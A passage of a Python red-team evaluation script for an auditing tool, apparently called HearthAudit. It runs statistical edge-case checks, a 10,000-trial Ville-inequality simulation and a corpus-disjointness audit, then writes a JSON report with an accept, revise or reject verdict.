        ok = abs(lo - (0.5 - 0.00310)) < 5e-5 and abs(hi - (0.5 + 0.00310)) < 5e-5
        return ok, f"lo={lo:.6f}, hi={hi:.6f}"

    # 2. POT-GPD tail quantile edge cases
    def s7_pot_const():
        r = stats.pot_gpd_tail_quantile([5.0] * 100)
        return math.isfinite(r["estimated_value"]) and r["degenerate"] == 1.0, str(r)

    def s7_pot_near_const():
        xs = [1.0 + 1e-13 * i for i in range(100)]
        r = stats.pot_gpd_tail_quantile(xs)
        return math.isfinite(r["estimated_value"]), str(r)

    def s7_pot_neg_huge():
        xs = [-1e100] * 5 + [0.0] * 80 + [1e100] * 15
        r = stats.pot_gpd_tail_quantile(xs)
        return math.isfinite(r["estimated_value"]), f"est={r['estimated_value']:.3e}, deg={r['degenerate']}"

    # 3. Conformal Risk Control edge cases
    def s7_crc_tied():
        r = stats.conformal_risk_control_lambda([0.5] * 20, [0.1] * 20, target_risk=0.2)
        return r["risk_controlled"] and r["crc_upper_risk"] <= 0.2, str(r)

    def s7_crc_all_zero():
        r = stats.conformal_risk_control_lambda([0.1 * i for i in range(20)], [0.0] * 20, target_risk=0.05)
        return r["risk_controlled"] and r["active_rate"] == 1.0, str(r)

    def s7_crc_all_max():
        r_feas = stats.conformal_risk_control_lambda([0.1 * i for i in range(20)], [1.0] * 20, target_risk=0.05)
        r_infeas = stats.conformal_risk_control_lambda([0.1 * i for i in range(20)], [1.0] * 20, target_risk=0.04)
        ok = (
            r_feas["risk_controlled"] and r_feas["active_rate"] == 0.0 and r_feas["conservative_fallback"]
            and (not r_infeas["risk_controlled"]) and r_infeas["conservative_fallback"]
        )
        return ok, f"feas={r_feas['risk_controlled']}/upper={r_feas['crc_upper_risk']:.4f}, infeas={r_infeas['risk_controlled']}/upper={r_infeas['crc_upper_risk']:.4f}"

    check("s7_01_cp_0_100k", "CP(0, 100000) exact", s7_cp_zero)
    check("s7_02_cp_100k_100k", "CP(100000, 100000) exact", s7_cp_all)
    check("s7_03_cp_50k_100k", "CP(50000, 100000) exact", s7_cp_half)
    check("s7_04_pot_constant", "POT-GPD constant array", s7_pot_const)
    check("s7_05_pot_near_const", "POT-GPD near-constant array", s7_pot_near_const)
    check("s7_06_pot_neg_huge", "POT-GPD negative/huge outliers", s7_pot_neg_huge)
    check("s7_07_crc_tied", "CRC tied scores", s7_crc_tied)
    check("s7_08_crc_all_zero", "CRC all-zero losses", s7_crc_all_zero)
    check("s7_09_crc_all_max", "CRC all-max losses", s7_crc_all_max)

    # 4. 10,000-trial adversarial H0 Ville check across tricky bounded [0,1] distributions
    n_trials = 10000
    horizon = 40
    mu0 = 0.95
    threshold = 20.0
    rng = random.Random(20261228)

    def gen_stream(dist: str) -> list[float]:
        if dist == "bimodal_0_1":
            return [1.0 if rng.random() < 0.95 else 0.0 for _ in range(horizon)]
        if dist == "bimodal_090_100":
            return [1.0 if rng.random() < 0.50 else 0.90 for _ in range(horizon)]
        if dist == "alternating_090_100":
            start = 0 if rng.random() < 0.5 else 1
            return [0.90 if ((i + start) % 2 == 0) else 1.0 for i in range(horizon)]
        # skewed 3-point: 0.0 (p=0.04), 0.95 (p=0.20), 1.0 (p=0.76) -> E[X]=0.95
        out: list[float] = []
        for _ in range(horizon):
            u = rng.random()
            if u < 0.04:
                out.append(0.0)
            elif u < 0.24:
                out.append(0.95)
            else:
                out.append(1.0)
        return out

    ville_results: dict[str, Any] = {}
    for dist in ("bimodal_0_1", "bimodal_090_100", "alternating_090_100", "skewed_3pt"):
        bm_cross = 0
        ed_cross = 0
        for _ in range(n_trials):
            s = gen_stream(dist)
            bm = stats.betting_martingale_eprocess(s, mu0=mu0, alpha=0.05, alternative="less")
            ed = stats.sequential_regression_edetector(s, baseline_mu0=mu0, delta_drop=0.05, threshold=threshold)
            if bm["max_e"] >= threshold:
                bm_cross += 1
            if ed["max_e"] >= threshold:
                ed_cross += 1
        bm_hi = _cp95_upper(bm_cross, n_trials)
        ed_hi = _cp95_upper(ed_cross, n_trials)
        ok_dist = (bm_hi <= 0.05) and (ed_hi <= 0.05)
        ville_results[dist] = {
            "n_trials": n_trials,
            "horizon": horizon,
            "betting_crossings": bm_cross,
            "betting_rate": round(bm_cross / n_trials, 6),
            "betting_cp95_upper": bm_hi,
            "edetector_crossings": ed_cross,
            "edetector_rate": round(ed_cross / n_trials, 6),
            "edetector_cp95_upper": ed_hi,
            "passes_ville_ci": ok_dist,
        }
        cases.append({
            "id": f"s7_ville_{dist}",
            "label": f"10k Ville H0 ({dist})",
            "caught": ok_dist,
            "note": f"bm={bm_cross}/{n_trials} (cp_hi={bm_hi}), ed={ed_cross}/{n_trials} (cp_hi={ed_hi})",
        })
        if not ok_dist:
            _record_finding(
                findings, f"RC1-V-{dist}", "ville_inequality_violation", "CRITICAL", "S7",
                f"Ville bound exceeded on {dist}: bm_hi={bm_hi}, ed_hi={ed_hi} (limit 0.05).",
            )

    caught = sum(1 for c in cases if c["caught"])
    return {
        "surface": "S7_stats_and_ville_10k",
        "adv_caught": caught,
        "adv_total": len(cases),
        "adv_ci95": _cp95_two(caught, len(cases)),
        "ctrl_fp": 0,
        "ctrl_total": 0,
        "ctrl_fp_ci95": [0.0, 0.0],
        "ville_10k": ville_results,
        "adversarial": cases,
    }


# ---------------------------------------------------------------------------
# Mandatory AM-67 Disjointness Proof against am1_auditing_corpus.json
# ---------------------------------------------------------------------------
def _extract_dev_texts(corpus: dict[str, Any]) -> list[dict[str, str]]:
    dev: list[dict[str, str]] = []
    suites = corpus.get("suites", {})
    for it in suites.get("minhash_disjointness", {}).get("items", []):
        dev.append({"id": f"{it['id']}_dev", "text": str(it["dev_text"])})
        dev.append({"id": f"{it['id']}_rt", "text": str(it["rt_text"])})
    for it in suites.get("cirs_selective_diffs", {}).get("items", []):
        dev.append({"id": it["id"], "text": json.dumps(it["changed_files"], sort_keys=True)})
    for it in suites.get("elder_and_apt_behavioral", {}).get("items", []):
        dev.append({"id": it["id"], "text": str(it.get("payload", ""))})
    return dev


def _collect_rt1_probe_texts() -> list[dict[str, str]]:
    rt: list[dict[str, str]] = []
    for cid, dev_txt, rt_txt in _LEAK_PAIRS:
        rt.append({"id": f"{cid}_src", "text": dev_txt})
        rt.append({"id": f"{cid}_mut", "text": rt_txt})
    for cid, b_txt, a_txt in _MINIMAL_PAIR_TWINS:
        rt.append({"id": f"{cid}_benign", "text": b_txt})
        rt.append({"id": f"{cid}_adv", "text": a_txt})
    return rt


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthAudit v1 Red-Team Round 1 Wargame")
    parser.add_argument("--out", required=True, help="Output JSON report path")
    args = parser.parse_args(argv)

    t0 = time.perf_counter()
    catalog = schema.load_catalog()
    findings: list[dict[str, Any]] = []

    s1 = run_surface1(catalog, findings)
    s2 = run_surface2(findings)
    s3 = run_surface3(findings)
    s4 = run_surface4(findings)
    s5 = run_surface5(findings)
    s6 = run_surface6(catalog, findings)
    s7 = run_surface7(findings)

    corpus = json.loads(CORPUS_PATH.read_text(encoding="utf-8"))
    dev_texts = _extract_dev_texts(corpus)
    rt_texts = _collect_rt1_probe_texts()
    disj_raw = meta_audit.audit_corpus_disjointness(dev_texts, rt_texts, jaccard_threshold=0.80, mode="h4_raw")
    disj_struct = meta_audit.audit_corpus_disjointness(dev_texts, rt_texts, jaccard_threshold=0.80, mode="h4b_structural")

    class_counts = Counter(f["class"] for f in findings)
    gt_chao1 = meta_audit.audit_good_turing_chao1(dict(class_counts))

    sev_counts = Counter(f["severity"] for f in findings)
    if sev_counts["CRITICAL"] > 0:
        verdict = "REJECT"
    elif sev_counts["HIGH"] > 0:
        verdict = "REVISE"
    else:
        verdict = "ACCEPT"

    report = {
        "schema_version": 1,
        "audit_round": "R1",
        "generated_at_utc": _dt.datetime.now(_dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "elapsed_s": round(time.perf_counter() - t0, 3),
        "verdict": verdict,
        "severity_counts": {k: sev_counts.get(k, 0) for k in ("CRITICAL", "HIGH", "MEDIUM", "LOW")},
        "disjointness_am67": {
            "h4_raw": {
                "dev_count": disj_raw["dev_count"],
                "rt_count": disj_raw["rt_count"],
                "exact_sha256_overlaps": disj_raw["exact_sha256_overlaps"],
                "near_duplicate_count": disj_raw["near_duplicate_count"],
                "max_jaccard": disj_raw["max_jaccard"],
                "near_duplicate_pairs": disj_raw["near_duplicate_pairs"],
            },
            "h4b_structural": {
                "dev_count": disj_struct["dev_count"],
                "rt_count": disj_struct["rt_count"],
                "exact_sha256_overlaps": disj_struct["exact_sha256_overlaps"],
                "near_duplicate_count": disj_struct["near_duplicate_count"],
                "max_jaccard": disj_struct["max_jaccard"],
                "near_duplicate_pairs": disj_struct["near_duplicate_pairs"],
                "minimal_pair_guards_triggered": disj_struct["minimal_pair_guards_triggered"],
            },
        },
        "good_turing_chao1": gt_chao1,
        "surfaces": [s1, s2, s3, s4, s5, s6, s7],
        "findings": findings,
    }

    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"Wargame R1 complete in {report['elapsed_s']}s | Verdict={verdict} | Findings={len(findings)} {dict(sev_counts)}")
    for s in report["surfaces"]:
        print(
            f"  {s['surface']:28s} adv={s['adv_caught']:2d}/{s['adv_total']:2d} {s['adv_ci95']} "
            f"| fp={s['ctrl_fp']}/{s['ctrl_total']}"
        )
    print(
        f"  AM-67 h4_raw: exact={disj_raw['exact_sha256_overlaps']} near={disj_raw['near_duplicate_count']} max_j={disj_raw['max_jaccard']}"
    )
    print(
        f"  AM-67 h4b:    exact={disj_struct['exact_sha256_overlaps']} near={disj_struct['near_duplicate_count']} max_j={disj_struct['max_jaccard']}"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
